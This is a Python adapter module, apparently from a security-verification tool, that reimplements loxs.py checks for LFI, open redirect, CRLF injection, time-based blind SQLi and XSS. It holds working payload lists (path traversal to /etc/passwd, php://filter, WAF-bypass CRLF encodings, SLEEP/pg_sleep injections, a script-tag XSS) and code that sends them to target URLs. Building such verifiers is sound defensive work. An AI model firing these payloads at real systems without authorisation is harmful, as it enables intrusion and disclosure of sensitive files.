"""
LoxsAdapter -- a native, non-interactive reimplementation of the detection
techniques in loxs.py (Coffinxp, 1hehaq, HexSh1dow, Naho, AnonKryptiQuz,
Hghost010 -- https://github.com/Coffinxp/loxs), adapted to this project's
BaseAdapter contract and evidence-bundle model.

Why a reimplementation and not a subprocess wrapper (the pattern used for
sqlmap/dalfox/wapiti elsewhere in app/hubs/): loxs.py is an interactive menu
CLI -- its scanner functions are nested closures inside `main()` that block
on `input()` and `prompt_toolkit.prompt()` for target URLs, payload file
paths, thread counts, and "generate report? y/n", with no argparse/flag
interface. Shelling out to it would mean scripting stdin against an
undocumented prompt sequence, which is exactly the kind of live-demo
failure surface PROJECT_SPEC.md §12 says to avoid ("another parser and
another live-demo failure surface"). Instead, this module extracts the same
five underlying detection techniques and runs them as plain function calls
that return a structured evidence dict -- the same shape sqlmap/dalfox/
wapiti's adapters already return.

Five techniques, one adapter, five entry points:
  - execute_lfi()           -- Local File Inclusion: path-traversal payload
                                + regex match against response body for a
                                known-file signature (e.g. /etc/passwd).
  - execute_open_redirect()  -- redirect-target payload + check the *raw*
                                Location header (redirects NOT followed) for
                                an unvalidated external destination. This is
                                a deliberate improvement over loxs.py's
                                original technique, which drives a real
                                headless Chrome tab through the redirect and
                                checks driver.current_url against a
                                hardcoded "google.com" canary -- that
                                actually leaves the authorized lab network.
                                Reading Location without following it proves
                                the same vulnerability with zero live
                                traffic to any third party.
  - execute_crlf()           -- CRLF/header-injection payload + regex match
                                for injected header/body markers, mirroring
                                loxs.py's REGEX_PATTERNS approach.
  - corroborate_sqli()       -- time-based blind SQLi (response_time
                                threshold), used only as a SECOND, INDEPENDENT
                                opinion once sqlmap has already called
                                TRUE_POSITIVE -- see sqli_verifier.py. Never
                                used as the sole verdict source: a naive
                                timing threshold is a legitimate technique
                                but too noisy standing alone (network jitter,
                                unrelated slow endpoints), which is exactly
                                why corroboration (spec-adjacent hackathon
                                novelty #1: cross-verifier corroboration
                                scoring) is the right way to use it.
  - corroborate_xss()         -- Selenium alert()-triggered DOM execution
                                check, used only as a second opinion once
                                dalfox has already called TRUE_POSITIVE.

Every entry point returns the same shape as the other adapters:
    {"evidence": {...}, "raw_result": ..., "raw_log": str, "error": str|None,
     "execution_time": float}
"""
import re
import time
import logging
from typing import Any, Dict, List, Optional
from urllib.parse import urlsplit, urlunsplit, parse_qs, urlencode, quote

import requests

from app.adapters.base_adapter import BaseAdapter
from app.config import settings
from app.models.verification_request import VerificationRequestModel

logger = logging.getLogger(__name__)

# A destination that is definitely NOT the target application. If a
# redirect payload makes it into the raw Location header unchanged/
# unvalidated, this is what an attacker's real payload would look like.
OPEN_REDIRECT_CANARY_HOST = "loxs-corroboration-canary.invalid"

LFI_PAYLOADS = [
    "../../../../../../../../etc/passwd",
    "..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2fetc%2fpasswd",
    "....//....//....//....//....//....//etc/passwd",
    "/etc/passwd%00",
    "php://filter/convert.base64-encode/resource=index",
    "..\\..\\..\\..\\..\\..\\windows\\win.ini",
]
# Same success-criteria approach as loxs.py's test_lfi(): regex signatures
# of a successfully-included sensitive file, not just a 200 status code.
LFI_SUCCESS_PATTERNS = [
    r"root:.*:0:0:",                    # /etc/passwd
    r"\[boot loader\]",                 # windows\win.ini
    r"; for 16-bit app support",        # windows\win.ini
    r"PD9waHA",                         # base64 of "<?php" (php://filter leak)
]

CRLF_PAYLOADS = [
    "%0d%0aSet-Cookie:loxs_crlf_probe=injected",
    "%0aSet-Cookie:loxs_crlf_probe=injected",
    "%0d%0aX-Loxs-CRLF-Probe:injected",
    "%E5%98%8A%E5%98%8DSet-Cookie:loxs_crlf_probe=injected",  # unicode-encoded CRLF, common WAF bypass
]
CRLF_SUCCESS_PATTERNS = [
    r"(?im)^set-cookie\s*:\s*loxs_crlf_probe=injected",
    r"(?im)^x-loxs-crlf-probe\s*:\s*injected",
]

OPEN_REDIRECT_TARGETS = [
    f"https://{OPEN_REDIRECT_CANARY_HOST}/",
    f"//{OPEN_REDIRECT_CANARY_HOST}/",
    f"/\\/{OPEN_REDIRECT_CANARY_HOST}/",
    f"https:{OPEN_REDIRECT_CANARY_HOST}",
]

# Time-based blind SQLi corroboration payloads: the classic "make the DB
# sleep" family. Same idea as loxs.py's response_time >= 10 heuristic --
# kept here ONLY as a second opinion (see corroborate_sqli() docstring).
SQLI_TIME_PAYLOADS = [
    "' AND SLEEP(5)-- -",
    "\" AND SLEEP(5)-- -",
    "'||pg_sleep(5)--",
    "1 waitfor delay '0:0:5'--",
]
SQLI_TIME_THRESHOLD_SECONDS = 4.5  # payload sleeps 5s; baseline subtracted below

# XSS corroboration payload: relies on a real alert() firing in a real DOM,
# same technique as loxs.py's run_xss_scanner (Selenium + WebDriverWait for
# EC.alert_is_present()).
XSS_ALERT_PAYLOAD = "\"'><script>alert('LOXS_CORROBORATION')</script>"


def _inject_param(url: str, param: str, value: str) -> str:
    """Sets `param` to `value` (already payload-encoded by the caller) in
    the query string of `url`, preserving other params."""
    scheme, netloc, path, query, fragment = urlsplit(url)
    query_params = parse_qs(query, keep_blank_values=True)
    query_params[param] = [value]
    new_query = urlencode(query_params, doseq=True)
    return urlunsplit((scheme, netloc, path, new_query, fragment))


def _publish(finding_id: Optional[str], stage: str, message: str, payload: Optional[str] = None, level: str = "INFO") -> None:
    """Best-effort live-console publish for Loxs's own payload loop.

    Loxs previously never pushed anything to the SSE live console -- the
    other adapters (sqlmap/dalfox/wapiti) all call
    live_console_manager.publish_event() as they run, which is what
    populates the "PAYLOAD DISCOVERED / TESTED" block in the live terminal
    UI, but Loxs only ever wrote to its own local log_lines/raw_log. That
    made LFI/Open-Redirect/CRLF verifications (and the SQLi/XSS
    corroboration passes) look silent/"missing" in the live console even
    though they were running. Import is local and every call is wrapped so
    a broken import or a request with no finding_id can never interrupt
    verification.
    """
    if not finding_id:
        return
    try:
        from app.streaming.live_console_manager import live_console_manager
        live_console_manager.publish_event(
            finding_id=finding_id,
            tool="Loxs",
            level=level,
            stage=stage,
            message=message,
            payload=payload,
        )
    except Exception:
        pass


def _base_evidence(tool_extra: Optional[Dict[str, Any]] = None) -> Dict[str, Any]:
    base = {
        "tool": "Loxs",
        "execution_status": "FAILED",
        "target_reachable": False,
        "verification_completed": False,
        "raw_output_parsed": False,
        "vulnerability_detected": False,
        "findings": [],
    }
    if tool_extra:
        base.update(tool_extra)
    return base


class LoxsAdapter(BaseAdapter):
    """See module docstring. Credits: loxs.py by Coffinxp, 1hehaq,
    HexSh1dow, Naho, AnonKryptiQuz, Hghost010."""

    def __init__(self):
        self.session = requests.Session()

    def _prime_session(self, request: VerificationRequestModel) -> None:
        """Forward the finding's session cookies/headers onto every request
        this adapter makes. This was completely missing before -- every
        Loxs check (LFI/CRLF/Open Redirect/SQLi & XSS corroboration) ran
        with a bare, unauthenticated requests.Session(), so against a target
        like DVWA that requires a PHPSESSID cookie to even reach the
        vulnerable page, every payload was being sent at an unauthenticated
        redirect/login page instead of the real target -- a silent,
        systemic false-negative source (LFI/CRLF findings coming back
        FALSE_POSITIVE not because the app is safe, but because the request
        never actually reached the vulnerable code path). Cleared and
        re-applied on every call (not just set once in __init__) because
        verifier classes reuse one LoxsAdapter instance across many
        different findings/requests -- reusing stale cookies across
        findings would be its own bug."""
        self.session.cookies.clear()
        if request.cookies:
            self.session.cookies.update(request.cookies)
        self.session.headers.clear()
        if request.headers:
            self.session.headers.update(request.headers)

    def health_check(self) -> bool:
        """Loxs is pure-Python + requests -- always "available" for the
        request-based checks (LFI/CRLF/open-redirect/SQLi-timing). Only the
        Selenium-based XSS corroboration has a separate, softer
        availability check (see is_selenium_available)."""
        return getattr(settings, "LOXS_ENABLED", True)

    @staticmethod
    def is_selenium_available() -> bool:
        try:
            import selenium  # noqa: F401
            return True
        except ImportError:
            return False

    # Satisfies BaseAdapter's abstract execute(); vulnerability-class
    # specific verifiers call the named methods below directly (same
    # pattern sqli_verifier.py uses for SqlMapAdapter's profile-aware
    # execute()).
    def execute(self, request: VerificationRequestModel) -> Dict[str, Any]:
        raise NotImplementedError(
            "LoxsAdapter is multi-technique -- call execute_lfi/"
            "execute_open_redirect/execute_crlf/corroborate_sqli/"
            "corroborate_xss directly."
        )

    # ---------------------------------------------------------
    # LFI
    # ---------------------------------------------------------

    def execute_lfi(self, request: VerificationRequestModel) -> Dict[str, Any]:
        self._prime_session(request)
        start_time = time.time()
        param = request.verification_metadata.get("parameter") if isinstance(request.verification_metadata, dict) else None
        url = request.target_url
        log_lines = []

        if not param:
            return self._result(
                start_time, log_lines,
                evidence=_base_evidence({"execution_status": "FAILED", "failure_reason": "No parameter to test."}),
                error="No parameter bound for LFI testing.",
            )

        findings = []
        _publish(request.finding_id, "START", f"[Loxs/LFI] Testing {len(LFI_PAYLOADS)} path-traversal payload(s) against parameter '{param}'.")
        try:
            for payload in LFI_PAYLOADS:
                test_url = _inject_param(url, param, payload)
                log_lines.append(f"[Loxs/LFI] GET {test_url}")
                _publish(request.finding_id, "PAYLOAD", f"[Loxs/LFI] GET {test_url}", payload=payload)
                try:
                    resp = self.session.get(test_url, timeout=settings.TIMEOUT_SECONDS, verify=False)
                except requests.exceptions.RequestException as e:
                    log_lines.append(f"[Loxs/LFI] request failed: {e}")
                    continue

                matched = [p for p in LFI_SUCCESS_PATTERNS if re.search(p, resp.text or "")]
                if resp.status_code == 200 and matched:
                    findings.append({"payload": payload, "url": test_url, "matched_patterns": matched, "status_code": resp.status_code})
                    log_lines.append(f"[Loxs/LFI] MATCH: {matched} at {test_url}")
                    _publish(request.finding_id, "EVIDENCE", f"[Loxs/LFI] MATCH: {matched} at {test_url}", payload=payload)

            evidence = _base_evidence({
                "execution_status": "SUCCESS",
                "target_reachable": True,
                "verification_completed": True,
                "raw_output_parsed": True,
                "vulnerability_detected": len(findings) > 0,
                "findings": findings,
                "parameter": param,
                "details": (
                    f"LFI confirmed via {len(findings)} payload(s) matching known-file signatures."
                    if findings else "No LFI signature matched across tested payloads."
                ),
            })
            return self._result(start_time, log_lines, evidence=evidence, raw_result=findings)
        except Exception as e:
            logger.error(f"Loxs LFI execution error: {e}")
            return self._result(
                start_time, log_lines,
                evidence=_base_evidence({"failure_reason": str(e), "details": f"LFI check crashed: {e}"}),
                error=str(e),
            )

    # ---------------------------------------------------------
    # CRLF / header injection
    # ---------------------------------------------------------

    def execute_crlf(self, request: VerificationRequestModel) -> Dict[str, Any]:
        self._prime_session(request)
        start_time = time.time()
        url = request.target_url
        log_lines = []
        findings = []

        _publish(request.finding_id, "START", f"[Loxs/CRLF] Testing {len(CRLF_PAYLOADS)} header-injection payload(s).")
        try:
            for payload in CRLF_PAYLOADS:
                test_url = f"{url}{payload}" if "?" not in payload else url
                log_lines.append(f"[Loxs/CRLF] GET {test_url}")
                _publish(request.finding_id, "PAYLOAD", f"[Loxs/CRLF] GET {test_url}", payload=payload)
                try:
                    resp = self.session.get(
                        test_url, timeout=settings.TIMEOUT_SECONDS, verify=False, allow_redirects=False
                    )
                except requests.exceptions.RequestException as e:
                    log_lines.append(f"[Loxs/CRLF] request failed: {e}")
                    continue

                # IMPORTANT: requests' resp.headers is a CaseInsensitiveDict --
                # a plain dict under the hood -- so when a server sends TWO
                # "Set-Cookie" lines (exactly what a successful CRLF/header
                # injection produces: the app's own original Set-Cookie PLUS
                # our injected one), .items() silently drops all but the
                # last one. That was making a genuinely successful injection
                # invisible to the pattern match below. Pull from the raw,
                # duplicate-preserving urllib3 HTTPHeaderDict instead (falls
                # back to resp.headers if resp.raw isn't available), and
                # also check resp.cookies directly since requests parses
                # ALL Set-Cookie headers (even duplicates) into the cookie
                # jar correctly regardless of the .headers dict collapsing.
                try:
                    raw_header_pairs = list(resp.raw.headers.items())
                except AttributeError:
                    raw_header_pairs = list(resp.headers.items())
                header_blob = "\n".join(f"{k}: {v}" for k, v in raw_header_pairs)

                matched = [p for p in CRLF_SUCCESS_PATTERNS if re.search(p, header_blob) or re.search(p, resp.text or "")]
                if "loxs_crlf_probe" in resp.cookies:
                    matched = matched or ["set-cookie:loxs_crlf_probe (via cookie jar)"]
                if matched:
                    findings.append({"payload": payload, "url": test_url, "matched_patterns": matched})
                    log_lines.append(f"[Loxs/CRLF] MATCH: {matched} at {test_url}")
                    _publish(request.finding_id, "EVIDENCE", f"[Loxs/CRLF] MATCH: {matched} at {test_url}", payload=payload)

            evidence = _base_evidence({
                "execution_status": "SUCCESS",
                "target_reachable": True,
                "verification_completed": True,
                "raw_output_parsed": True,
                "vulnerability_detected": len(findings) > 0,
                "findings": findings,
                "details": (
                    f"CRLF/header injection confirmed via {len(findings)} payload(s)."
                    if findings else "No injected header/cookie marker observed in any response."
                ),
            })
            return self._result(start_time, log_lines, evidence=evidence, raw_result=findings)
        except Exception as e:
            logger.error(f"Loxs CRLF execution error: {e}")
            return self._result(
                start_time, log_lines,
                evidence=_base_evidence({"failure_reason": str(e), "details": f"CRLF check crashed: {e}"}),
                error=str(e),
            )

    # ---------------------------------------------------------
    # Open Redirect
    # ---------------------------------------------------------

    def execute_open_redirect(self, request: VerificationRequestModel) -> Dict[str, Any]:
        self._prime_session(request)
        start_time = time.time()
        param = request.verification_metadata.get("parameter") if isinstance(request.verification_metadata, dict) else None
        url = request.target_url
        log_lines = []

        if not param:
            return self._result(
                start_time, log_lines,
                evidence=_base_evidence({"execution_status": "FAILED", "failure_reason": "No parameter to test."}),
                error="No parameter bound for open-redirect testing.",
            )

        findings = []
        _publish(request.finding_id, "START", f"[Loxs/OpenRedirect] Testing {len(OPEN_REDIRECT_TARGETS)} redirect-target payload(s) against parameter '{param}'.")
        try:
            for target in OPEN_REDIRECT_TARGETS:
                test_url = _inject_param(url, param, target)
                log_lines.append(f"[Loxs/OpenRedirect] GET {test_url} (redirects NOT followed)")
                _publish(request.finding_id, "PAYLOAD", f"[Loxs/OpenRedirect] GET {test_url} (redirects NOT followed)", payload=target)
                try:
                    resp = self.session.get(
                        test_url, timeout=settings.TIMEOUT_SECONDS, verify=False, allow_redirects=False
                    )
                except requests.exceptions.RequestException as e:
                    log_lines.append(f"[Loxs/OpenRedirect] request failed: {e}")
                    continue

                location = resp.headers.get("Location", "")
                if resp.status_code in (301, 302, 303, 307, 308) and OPEN_REDIRECT_CANARY_HOST in location:
                    findings.append({"payload": target, "url": test_url, "location_header": location, "status_code": resp.status_code})
                    log_lines.append(f"[Loxs/OpenRedirect] MATCH: Location: {location}")
                    _publish(request.finding_id, "EVIDENCE", f"[Loxs/OpenRedirect] MATCH: Location: {location}", payload=target)

            evidence = _base_evidence({
                "execution_status": "SUCCESS",
                "target_reachable": True,
                "verification_completed": True,
                "raw_output_parsed": True,
                "vulnerability_detected": len(findings) > 0,
                "findings": findings,
                "parameter": param,
                "details": (
                    f"Open redirect confirmed: application echoes an external canary URL "
                    f"({OPEN_REDIRECT_CANARY_HOST}) straight into the Location header for {len(findings)} payload(s)."
                    if findings else "No redirect target was echoed unvalidated into Location."
                ),
            })
            return self._result(start_time, log_lines, evidence=evidence, raw_result=findings)
        except Exception as e:
            logger.error(f"Loxs open-redirect execution error: {e}")
            return self._result(
                start_time, log_lines,
                evidence=_base_evidence({"failure_reason": str(e), "details": f"Open-redirect check crashed: {e}"}),
                error=str(e),
            )

    # ---------------------------------------------------------
    # Corroboration (spec-adjacent hackathon novelty #1): SECOND, INDEPENDENT
    # opinions only -- never called unless the primary tool (sqlmap/dalfox)
    # already reached TRUE_POSITIVE. See sqli_verifier.py / xss_verifier.py.
    # ---------------------------------------------------------

    def corroborate_sqli(self, request: VerificationRequestModel) -> Dict[str, Any]:
        """Time-based blind SQLi, used only as a second opinion once sqlmap
        has already confirmed. A single timing threshold is noisy on its
        own (this is exactly why it's corroboration, not a verdict)."""
        self._prime_session(request)
        start_time = time.time()
        param = request.verification_metadata.get("parameter") if isinstance(request.verification_metadata, dict) else None
        url = request.target_url
        log_lines = []

        if not param:
            return self._result(start_time, log_lines, evidence=_base_evidence({"failure_reason": "No parameter."}), error="No parameter.")

        try:
            # Baseline timing on the unmodified request, so a slow endpoint
            # in general doesn't get mistaken for a sleep-based injection.
            baseline_start = time.time()
            try:
                self.session.get(url, timeout=settings.TIMEOUT_SECONDS, verify=False)
            except requests.exceptions.RequestException:
                pass
            baseline = time.time() - baseline_start

            _publish(request.finding_id, "START", f"[Loxs/SQLiCorroboration] Testing {len(SQLI_TIME_PAYLOADS)} time-based payload(s) against parameter '{param}' (baseline {baseline:.2f}s).")
            confirmed_payload = None
            for payload in SQLI_TIME_PAYLOADS:
                test_url = _inject_param(url, param, payload)
                _publish(request.finding_id, "PAYLOAD", f"[Loxs/SQLiCorroboration] GET {test_url}", payload=payload)
                t0 = time.time()
                try:
                    self.session.get(test_url, timeout=settings.TIMEOUT_SECONDS + 6, verify=False)
                except requests.exceptions.RequestException:
                    continue
                elapsed = time.time() - t0
                log_lines.append(f"[Loxs/SQLiCorroboration] {payload!r} -> {elapsed:.2f}s (baseline {baseline:.2f}s)")
                if (elapsed - baseline) >= SQLI_TIME_THRESHOLD_SECONDS:
                    confirmed_payload = payload
                    _publish(request.finding_id, "EVIDENCE", f"[Loxs/SQLiCorroboration] CONFIRMED: {payload!r} delayed response by {elapsed - baseline:.2f}s (threshold {SQLI_TIME_THRESHOLD_SECONDS}s)", payload=payload)
                    break

            vulnerable = confirmed_payload is not None
            evidence = _base_evidence({
                "execution_status": "SUCCESS",
                "target_reachable": True,
                "verification_completed": True,
                "raw_output_parsed": True,
                "vulnerability_detected": vulnerable,
                "findings": [confirmed_payload] if confirmed_payload else [],
                "baseline_response_time": round(baseline, 2),
                "details": (
                    f"Time-based blind SQLi corroborated via payload {confirmed_payload!r}."
                    if vulnerable else "Time-based probe did not reproduce a delay above threshold."
                ),
            })
            return self._result(start_time, log_lines, evidence=evidence, raw_result=confirmed_payload)
        except Exception as e:
            logger.error(f"Loxs SQLi corroboration error: {e}")
            return self._result(start_time, log_lines, evidence=_base_evidence({"failure_reason": str(e)}), error=str(e))

    def corroborate_xss(self, request: VerificationRequestModel) -> Dict[str, Any]:
        """Selenium alert()-triggered DOM execution check, used only as a
        second opinion once dalfox has already confirmed."""
        start_time = time.time()
        param = request.verification_metadata.get("parameter") if isinstance(request.verification_metadata, dict) else None
        url = request.target_url
        log_lines = []

        if not self.is_selenium_available():
            return self._result(
                start_time, log_lines,
                evidence=_base_evidence({"failure_reason": "selenium not installed", "details": "XSS corroboration skipped: selenium not installed."}),
                error="selenium not installed",
            )
        if not param:
            return self._result(start_time, log_lines, evidence=_base_evidence({"failure_reason": "No parameter."}), error="No parameter.")

        driver = None
        try:
            from selenium import webdriver
            from selenium.webdriver.chrome.options import Options
            from selenium.webdriver.support.ui import WebDriverWait
            from selenium.webdriver.support import expected_conditions as EC
            from selenium.common.exceptions import TimeoutException, WebDriverException

            test_url = _inject_param(url, param, XSS_ALERT_PAYLOAD)
            log_lines.append(f"[Loxs/XSSCorroboration] Loading {test_url} in headless Chrome")
            _publish(request.finding_id, "PAYLOAD", f"[Loxs/XSSCorroboration] Loading {test_url} in headless Chrome", payload=XSS_ALERT_PAYLOAD)

            import os as _os
            chrome_options = Options()
            chrome_options.add_argument("--headless=new")
            chrome_options.add_argument("--no-sandbox")
            chrome_options.add_argument("--disable-dev-shm-usage")
            chrome_options.add_argument("--disable-gpu")
            chrome_bin = _os.environ.get("CHROME_BIN")
            if chrome_bin:
                chrome_options.binary_location = chrome_bin

            from selenium.webdriver.chrome.service import Service
            driver = None
            system_chromedriver = _os.environ.get("CHROMEDRIVER_PATH")

            # Prefer a chromedriver already on the box (apt-installed
            # chromium-driver in the Docker image, see Dockerfile) --
            # fast and works fully offline. webdriver-manager's network
            # fetch is only a fallback for a bare host install, and
            # Selenium's own PATH auto-discovery is the last resort.
            if system_chromedriver and _os.path.exists(system_chromedriver):
                try:
                    driver = webdriver.Chrome(service=Service(system_chromedriver), options=chrome_options)
                except Exception:
                    driver = None
            if driver is None:
                try:
                    from webdriver_manager.chrome import ChromeDriverManager
                    service = Service(ChromeDriverManager().install())
                    driver = webdriver.Chrome(service=service, options=chrome_options)
                except Exception:
                    # Last resort: whatever chromedriver Selenium Manager
                    # can auto-discover on PATH. Must never crash verification.
                    driver = webdriver.Chrome(options=chrome_options)

            driver.set_page_load_timeout(15)

            # Selenium can only set cookies for a domain AFTER a page on
            # that domain has already loaded once -- add_cookie() before
            # any navigation just raises InvalidCookieDomainException. This
            # was missing entirely, so the corroboration pass always ran
            # unauthenticated even when the finding carried a real session
            # cookie, which on a target like DVWA means it never actually
            # reached the vulnerable page in the first place.
            if request.cookies:
                try:
                    driver.get(url)
                    for name, value in request.cookies.items():
                        try:
                            driver.add_cookie({"name": name, "value": str(value)})
                        except Exception:
                            pass
                except (TimeoutException, WebDriverException):
                    pass

            driver.get(test_url)

            alert_fired = False
            alert_text = None
            try:
                alert = WebDriverWait(driver, 5).until(EC.alert_is_present())
                alert_text = alert.text
                alert_fired = bool(alert_text)
                # Screenshot BEFORE accept(): native JS alert() dialogs are
                # OS/browser chrome, not part of the page's render tree, so
                # headless Chrome cannot capture the dialog box itself in a
                # screenshot either way -- but capturing here still proves
                # the page reached the alert-present state for this exact
                # payload/URL, which is the PoC evidence that matters.
                screenshot_path = self._maybe_capture_screenshot(driver, request, XSS_ALERT_PAYLOAD, log_lines)
                alert.accept()
            except TimeoutException:
                alert_fired = False
                screenshot_path = None

            log_lines.append(f"[Loxs/XSSCorroboration] alert_fired={alert_fired} alert_text={alert_text!r}")
            if alert_fired:
                _publish(request.finding_id, "EVIDENCE", f"[Loxs/XSSCorroboration] alert() fired: {alert_text!r}", payload=XSS_ALERT_PAYLOAD)

            evidence = _base_evidence({
                "execution_status": "SUCCESS",
                "target_reachable": True,
                "verification_completed": True,
                "raw_output_parsed": True,
                "vulnerability_detected": alert_fired,
                "findings": [{"payload": XSS_ALERT_PAYLOAD, "alert_text": alert_text}] if alert_fired else [],
                "details": (
                    "DOM execution corroborated: injected script fired a real alert() in headless Chrome."
                    if alert_fired else "Payload did not trigger a JS alert() in a real DOM."
                ),
                "poc_screenshot": screenshot_path,
            })
            return self._result(start_time, log_lines, evidence=evidence, raw_result=alert_text)
        except Exception as e:
            logger.error(f"Loxs XSS corroboration error: {e}")
            return self._result(
                start_time, log_lines,
                evidence=_base_evidence({"failure_reason": str(e), "details": f"XSS corroboration crashed/unavailable: {e}"}),
                error=str(e),
            )
        finally:
            if driver is not None:
                try:
                    driver.quit()
                except Exception:
                    pass

    # ---------------------------------------------------------
    # PoC screenshot capture (hackathon novelty #4). Gated by
    # ENABLE_POC_SCREENSHOTS so a demo box without a writable evidence dir
    # or with screenshots disabled never has this on the critical path --
    # any failure here is swallowed and returns None, never raised.
    # ---------------------------------------------------------

    @staticmethod
    def _maybe_capture_screenshot(driver, request: VerificationRequestModel, payload: str, log_lines: List[str]) -> Optional[str]:
        if not getattr(settings, "ENABLE_POC_SCREENSHOTS", False):
            return None
        try:
            import re as _re
            shot_dir = settings.EVIDENCE_SCREENSHOT_DIR
            shot_dir.mkdir(parents=True, exist_ok=True)
            safe_finding_id = _re.sub(r"[^A-Za-z0-9_-]", "_", request.finding_id or "unknown")
            filename = f"xss_poc_{safe_finding_id}_{int(time.time() * 1000)}.png"
            filepath = shot_dir / filename
            driver.save_screenshot(str(filepath))
            log_lines.append(f"[Loxs/XSSCorroboration] PoC screenshot saved: {filename}")
            # Served via the app-wide StaticFiles mount at "/" (app/main.py),
            # since EVIDENCE_SCREENSHOT_DIR defaults under app/static/.
            return f"/evidence_screenshots/{filename}"
        except Exception as e:
            logger.warning(f"XSS PoC screenshot capture failed for {request.finding_id}: {e}")
            log_lines.append(f"[Loxs/XSSCorroboration] screenshot capture failed: {e}")
            return None

    @staticmethod
    def _result(start_time: float, log_lines: List[str], evidence: Dict[str, Any], raw_result: Any = None, error: Optional[str] = None) -> Dict[str, Any]:
        return {
            "evidence": evidence,
            "raw_result": raw_result,
            "raw_log": "\n".join(log_lines),
            "error": error,
            "execution_time": time.time() - start_time,
        }
